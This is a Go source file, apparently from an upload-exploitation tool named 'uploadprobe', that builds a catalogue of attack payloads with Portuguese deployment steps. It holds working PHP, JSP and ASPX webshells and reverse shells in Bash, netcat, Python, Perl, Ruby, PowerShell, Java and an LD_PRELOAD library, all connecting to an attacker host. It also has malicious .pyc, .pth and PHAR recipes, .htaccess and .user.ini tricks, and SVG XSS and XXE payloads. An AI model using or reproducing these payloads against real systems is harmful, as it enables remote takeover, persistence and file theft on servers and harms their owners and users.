package main

import (
	"fmt"
	"strings"
)

type Payload struct {
	Nome     string
	Lang     string
	Ext      string
	CT       string
	Builder  bool
	ExtFixa  bool
	NomeFixo string
	Descr    string
	Gen      func(o *options) (conteudo string, instrucao string)
	Build    func(o *options) (artefato []byte, nota string, err error)
}

var catalogoPayloads = []Payload{
	{
		Nome: "php", Lang: "php", Ext: ".php", Descr: "webshell PHP: executa ?cmd= (ou &0= no curto)",
		Gen: func(o *options) (string, string) {
			return "<?php // uploadprobe\nif(isset($_REQUEST['cmd'])){echo '<pre>';system($_REQUEST['cmd']);echo '</pre>';}\nelse{echo shell_exec(" + phpQuote(o.cmd) + ");}\n", ""
		},
	},
	{
		Nome: "php-min", Lang: "php", Ext: ".php", Descr: "webshell PHP mínimo (`<?=`system($_GET[0])`?>`), para filtro de tamanho",
		Gen: func(o *options) (string, string) {
			return "<?=`" + o.cmd + "`?>", ""
		},
	},
	{
		Nome: "php-rev", Lang: "php", Ext: ".php", Descr: "reverse shell PHP para -lhost:-lport",
		Gen: func(o *options) (string, string) {
			return fmt.Sprintf("<?php $s=fsockopen(%q,%d);$p=proc_open(\"/bin/sh -i\",array(0=>$s,1=>$s,2=>$s),$pipes);?>\n", o.lhost, o.lport),
				exigeRev(o)
		},
	},
	{
		Nome: "phar", Lang: "php", Ext: ".phar", Builder: true, ExtFixa: true,
		Descr: "polyglot PHAR (desserialização/inclusão): receita PHP para montar o .phar",
		Gen: func(o *options) (string, string) {
			src := "<?php // uploadprobe: gera um shell.phar. Rode com  php -d phar.readonly=0 build_phar.php\n" +
				"$p=new Phar('shell.phar');$p->startBuffering();\n" +
				"$p->addFromString('x.php', '<?php system($_REQUEST[\"cmd\"]); __HALT_COMPILER();');\n" +
				"$p->setStub('<?php Phar::mapPhar(); include \"phar://\".__FILE__.\"/x.php\"; __HALT_COMPILER();');\n" +
				"$p->stopBuffering();\n"
			return src, "1) php -d phar.readonly=0 build_phar.php  → gera shell.phar\n" +
				"2) suba com  uploadprobe -u <url> -file shell.phar -name shell.phar\n" +
				"3) dispare a inclusão (phar://) ou a desserialização do alvo"
		},
	},
	{
		Nome: "htaccess", Lang: "web", Ext: ".htaccess", CT: "text/plain", ExtFixa: true, NomeFixo: ".htaccess",
		Descr: "força o Apache a executar como PHP a extensão de -ext (sobe ANTES do shell)",
		Gen: func(o *options) (string, string) {
			ext := primeiroExt(o)
			return "# uploadprobe\nAddType application/x-httpd-php " + ext + "\nAddHandler application/x-httpd-php " + ext + "\n",
				"suba este .htaccess na pasta de upload; depois suba o shell com essa extensão (" + ext + ")"
		},
	},

	{
		Nome: "python-src", Lang: "python", Ext: ".py",
		Descr: "módulo .py que executa no import (sobrescreve um módulo importado pelo alvo)",
		Gen: func(o *options) (string, string) {
			return pyModulo(o), "grave sobre um módulo que o alvo IMPORTA (ex.: utils.py). Roda no próximo import/processo."
		},
	},
	{
		Nome: "python-pth", Lang: "python", Ext: ".pth", ExtFixa: true,
		Descr: ".pth do site-packages: a linha `import ...` roda em TODO start do interpretador",
		Gen: func(o *options) (string, string) {
			return "import os; os." + pyRun(o) + "\n",
				"grave em site-packages (ex.: /usr/lib/python3/dist-packages/x.pth). Roda no próximo processo Python."
		},
	},
	{
		Nome: "python-sitecustomize", Lang: "python", Ext: ".py",
		Descr: "sitecustomize.py / usercustomize.py: roda na inicialização de todo interpretador",
		Gen: func(o *options) (string, string) {
			return pyModulo(o), "grave como sitecustomize.py num diretório do sys.path (ou usercustomize.py no site do usuário)."
		},
	},
	{
		Nome: "python-pyc", Lang: "python", Ext: ".pyc", Builder: true, ExtFixa: true,
		Descr: "receita p/ remontar um .pyc do __pycache__ (magic+mtime+tamanho do .py original)",
		Gen: func(o *options) (string, string) {
			src := "#!/usr/bin/env python3\n" +
				"# uploadprobe: remonta um .pyc malicioso. O interpretador SÓ aceita o .pyc\n" +
				"# se magic, mtime e tamanho baterem com o .py original — por isso ALVO_PY\n" +
				"# aponta para o fonte cujo __pycache__ você vai sobrescrever.\n" +
				"import importlib.util, marshal, struct, os\n" +
				"ALVO_PY = 'ALVO.py'          # o .py cujo __pycache__/<x>.pyc você sobrescreve\n" +
				"PAYLOAD = " + pyStrLit("import os\nos."+pyRun(o)) + "\n" +
				"code = compile(PAYLOAD, ALVO_PY, 'exec')\n" +
				"mtime = int(os.path.getmtime(ALVO_PY)) if os.path.exists(ALVO_PY) else 0\n" +
				"size  = os.path.getsize(ALVO_PY) if os.path.exists(ALVO_PY) else 0\n" +
				"blob  = importlib.util.MAGIC_NUMBER\n" +
				"blob += struct.pack('<I', 0)           # bit field\n" +
				"blob += struct.pack('<I', mtime)\n" +
				"blob += struct.pack('<I', size)\n" +
				"blob += marshal.dumps(code)\n" +
				"open('out.pyc','wb').write(blob)\n" +
				"print('gravado out.pyc para', ALVO_PY)\n"
			return src, "1) copie o ALVO.py do alvo (ou acerte mtime/size na mão — o header valida os 3)\n" +
				"2) python3 build_pyc.py  → gera out.pyc\n" +
				"3) uploadprobe -u <url> -file out.pyc -name <alvo>.cpython-3X.pyc\n" +
				"4) o RCE dispara no PRÓXIMO import do módulo (novo processo/worker)"
		},
	},
	{
		Nome: "python-so", Lang: "python", Ext: ".so", Builder: true, ExtFixa: true,
		Descr: "módulo Cython compilado em .so (importado ANTES do .py); compila sozinho com -py/-pyver",
		Build: buildCythonSO,
		Gen: func(o *options) (string, string) {
			return fontePyx(o), "1) salve como modulo.pyx\n" +
				"2) cythonize -i modulo.pyx   (precisa de cython + gcc + python3-dev DA VERSÃO DO ALVO)\n" +
				"3) mv modulo.cpython-3X-*.so modulo.so\n" +
				"4) uploadprobe -u <url> -file modulo.so -name <modulo>.so\n" +
				"5) o RCE dispara no PRÓXIMO import do módulo (novo processo/worker)"
		},
	},
	{
		Nome: "so-ctor", Lang: "generic", Ext: ".so", ExtFixa: true,
		Descr: "biblioteca .so compilada (gcc) que executa no carregamento — plugin .so, ctypes, LD_PRELOAD",
		Build: buildSoCtor,
		Gen: func(o *options) (string, string) {
			return fonteSoCtor(o), "gcc indisponível: salve como x.c e rode  gcc -shared -fPIC -o x.so x.c"
		},
	},

	{
		Nome: "jsp", Lang: "jsp", Ext: ".jsp", Descr: "webshell JSP: executa ?cmd=",
		Gen: func(o *options) (string, string) {
			return "<%@ page import=\"java.util.*,java.io.*\"%><% String c=request.getParameter(\"cmd\"); " +
				"if(c!=null){ Process p=Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",c}); " +
				"BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream())); " +
				"String l; while((l=r.readLine())!=null){ out.println(l); } } else { out.println(\"uploadprobe\"); } %>\n", ""
		},
	},
	{
		Nome: "jsp-rev", Lang: "jsp", Ext: ".jsp", Descr: "reverse shell JSP para -lhost:-lport",
		Gen: func(o *options) (string, string) { return genJSPRev(o) },
	},
	{
		Nome: "aspx", Lang: "aspx", Ext: ".aspx", Descr: "webshell ASPX (.NET): executa ?cmd=",
		Gen: func(o *options) (string, string) {
			return "<%@ Page Language=\"C#\"%><%@ Import Namespace=\"System.Diagnostics\"%><% " +
				"string c=Request[\"cmd\"]; if(c!=null){ var psi=new ProcessStartInfo(\"cmd.exe\",\"/c \"+c){RedirectStandardOutput=true,UseShellExecute=false}; " +
				"var p=Process.Start(psi); Response.Write(\"<pre>\"+p.StandardOutput.ReadToEnd()+\"</pre>\"); } %>\n", ""
		},
	},

	{
		Nome: "bash-rev", Lang: "generic", Ext: ".sh", CT: "text/x-shellscript",
		Descr: "reverse shell Bash via /dev/tcp",
		Gen: func(o *options) (string, string) {
			return repLH(o, "#!/bin/bash\nbash -i >& /dev/tcp/LHOST/LPORT 0>&1\n"), exigeRev(o)
		},
	},
	{
		Nome: "nc-rev", Lang: "generic", Ext: ".sh", CT: "text/x-shellscript",
		Descr: "reverse shell via netcat + FIFO (quando o nc não tem -e)",
		Gen: func(o *options) (string, string) {
			return repLH(o, "#!/bin/sh\nrm -f /tmp/u;mkfifo /tmp/u;cat /tmp/u|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/u\n"), exigeRev(o)
		},
	},
	{
		Nome: "python-rev", Lang: "python", Ext: ".py",
		Descr: "reverse shell Python autônomo (roda como script, não no import)",
		Gen: func(o *options) (string, string) {
			return repLH(o, "import socket,subprocess,os\n"+
				"s=socket.socket();s.connect((\"LHOST\",LPORT))\n"+
				"[os.dup2(s.fileno(),f) for f in (0,1,2)]\n"+
				"subprocess.call([\"/bin/sh\",\"-i\"])\n"), exigeRev(o)
		},
	},
	{
		Nome: "perl-rev", Lang: "generic", Ext: ".pl", Descr: "reverse shell Perl",
		Gen: func(o *options) (string, string) {
			return repLH(o, "use Socket;$i=\"LHOST\";$p=LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"+
				"if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};\n"), exigeRev(o)
		},
	},
	{
		Nome: "ruby-rev", Lang: "generic", Ext: ".rb", Descr: "reverse shell Ruby",
		Gen: func(o *options) (string, string) {
			return repLH(o, "require 'socket';s=TCPSocket.new(\"LHOST\",LPORT);$stdin.reopen(s);$stdout.reopen(s);$stderr.reopen(s);exec(\"/bin/sh -i\")\n"), exigeRev(o)
		},
	},
	{
		Nome: "powershell-rev", Lang: "generic", Ext: ".ps1", Descr: "reverse shell PowerShell (Windows)",
		Gen: func(o *options) (string, string) {
			return repLH(o, "$c=New-Object System.Net.Sockets.TCPClient(\"LHOST\",LPORT);$s=$c.GetStream();"+
				"[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"+
				"$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"+
				"$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"+
				"$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}\n"), exigeRev(o)
		},
	},
	{
		Nome: "war", Lang: "jsp", Ext: ".war", Builder: true,
		Descr: "reverse shell JSP empacotado em .war (Tomcat manager): receita com jar",
		Gen: func(o *options) (string, string) {
			corpo, _ := genJSPRev(o)
			return corpo, "1) salve o conteúdo acima como shell.jsp\n" +
				"2) mkdir -p war/ && cp shell.jsp war/ && (cd war && jar -cvf ../shell.war .)\n" +
				"3) suba o shell.war (deploy do Tomcat manager) e acesse /shell/shell.jsp\n" +
				"   " + exigeRev(o)
		},
	},
	{
		Nome: "java-rev", Lang: "jsp", Ext: ".java", Builder: true,
		Descr: "reverse shell Java (fonte .java): receita com javac",
		Gen: func(o *options) (string, string) {
			src := repLH(o, "// uploadprobe: reverse shell Java. javac Rev.java\nimport java.io.*;import java.net.*;\n"+
				"public class Rev{public static void main(String[] a)throws Exception{\n"+
				"  Socket s=new Socket(\"LHOST\",LPORT);\n"+
				"  Process p=new ProcessBuilder(\"/bin/sh\",\"-i\").redirectErrorStream(true).start();\n"+
				"  InputStream pi=p.getInputStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();\n"+
				"  while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(si.available()>0)po.write(si.read());\n"+
				"    so.flush();po.flush();try{Thread.sleep(50);p.exitValue();break;}catch(Exception e){}}}}\n")
			return src, "1) salve como Rev.java\n2) javac Rev.java\n3) suba/execute a Rev.class no alvo\n   " + exigeRev(o)
		},
	},
	{
		Nome: "so-preload", Lang: "generic", Ext: ".so", Builder: true, ExtFixa: true,
		Descr: "reverse shell .so para LD_PRELOAD (constructor); compila aqui com gcc",
		Build: buildSoPreload,
		Gen: func(o *options) (string, string) {
			return fonteSoPreload(o), "1) salve como rev.c\n2) gcc -shared -fPIC -o rev.so rev.c\n" +
				"3) suba rev.so; dispare com LD_PRELOAD=./rev.so <qualquer binário> (ou upload sobre um .so importado)\n   " + exigeRev(o)
		},
	},

	{
		Nome: "svg-xss", Lang: "web", Ext: ".svg", CT: "image/svg+xml",
		Descr: "SVG com script embutido: XSS armazenado quando o upload é servido inline",
		Gen: func(o *options) (string, string) {
			js := o.cmd
			if js == "id" || js == "" {
				js = "alert(document.domain)"
			}
			return "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"1\" height=\"1\" onload=\"" + js + "\"/>\n", ""
		},
	},
	{
		Nome: "svg-xxe", Lang: "web", Ext: ".svg", CT: "image/svg+xml",
		Descr: "SVG com XXE: se o servidor RENDERIZA/converte o SVG com entidades ligadas, lê arquivo local ou faz SSRF cego",
		Gen: func(o *options) (string, string) {
			alvo := "file:///etc/passwd"
			if o.cmd != "" && o.cmd != "id" {
				alvo = o.cmd
			}
			return "<?xml version=\"1.0\"?>\n<!DOCTYPE svg [<!ENTITY xxe SYSTEM \"" + alvo + "\">]>\n" +
					"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"200\" height=\"60\"><text x=\"0\" y=\"20\">&xxe;</text></svg>\n",
				"suba e veja se " + alvo + " aparece na imagem renderizada; para SSRF cego use -cmd http://<oob>/x e observe o oobcatch"
		},
	},
	{
		Nome: "user-ini", Lang: "web", Ext: ".user.ini", CT: "text/plain", ExtFixa: true, NomeFixo: ".user.ini",
		Descr: "PHP-FPM/CGI: auto_prepend_file inclui o payload em TODA página PHP da pasta — RCE sem subir um .php",
		Gen: func(o *options) (string, string) {
			prepend := "shell.gif"
			if o.name != "" {
				prepend = o.name
			}
			return "auto_prepend_file=" + prepend + "\n",
				"1) suba este .user.ini na pasta de upload\n" +
					"2) suba um PHP disfarçado de imagem (bytes mágicos GIF89a + <?php ...?>) com o nome " + prepend + "\n" +
					"3) acesse qualquer .php da pasta: o auto_prepend_file inclui o " + prepend + " antes dele (efeito no reload do FPM, ~5 min)"
		},
	},
}

func genJSPRev(o *options) (string, string) {
	return fmt.Sprintf("<%%@ page import=\"java.io.*,java.net.*\"%%><%% "+
		"Socket s=new Socket(%q,%d); Process p=Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-i\"}); "+
		"InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream(); "+
		"OutputStream po=p.getOutputStream(),so=s.getOutputStream(); "+
		"while(!s.isClosed()){ while(pi.available()>0)so.write(pi.read()); while(pe.available()>0)so.write(pe.read()); "+
		"while(si.available()>0)po.write(si.read()); so.flush();po.flush();Thread.sleep(50); "+
		"try{p.exitValue();break;}catch(Exception e){} } %%>\n", o.lhost, o.lport), exigeRev(o)
}

func acharPayload(nome string) (Payload, bool) {
	for _, p := range catalogoPayloads {
		if p.Nome == nome {
			return p, true
		}
	}
	return Payload{}, false
}

func pyRun(o *options) string {
	if o.lhost != "" {
		return fmt.Sprintf("system(%s)", pyStrLit(
			fmt.Sprintf("python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"%s\",%d));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
				o.lhost, o.lport)))
	}
	return fmt.Sprintf("system(%s)", pyStrLit(o.cmd))
}

func pyModulo(o *options) string {
	return "import os\nos." + pyRun(o) + "\n"
}

func repLH(o *options, s string) string {
	return strings.NewReplacer("LHOST", o.lhost, "LPORT", fmt.Sprint(o.lport)).Replace(s)
}

func exigeRev(o *options) string {
	if o.lhost == "" {
		return "AVISO: -lhost/-lport não informados — o payload aponta para um destino vazio. Suba um revlistener e passe -lhost <IP da VPN> -lport <porta>."
	}
	return "aponte um revlistener para " + o.lhost + ":" + fmt.Sprint(o.lport) + " antes de disparar"
}

func primeiroExt(o *options) string {
	if len(o.exts) > 0 {
		return normExt(o.exts[0])
	}
	return ".l33t"
}

func pyStrLit(s string) string {
	r := strings.NewReplacer("\\", "\\\\", "\"", "\\\"", "\n", "\\n", "\r", "\\r")
	return "\"" + r.Replace(s) + "\""
}

func phpQuote(s string) string {
	r := strings.NewReplacer("\\", "\\\\", "'", "\\'")
	return "'" + r.Replace(s) + "'"
}
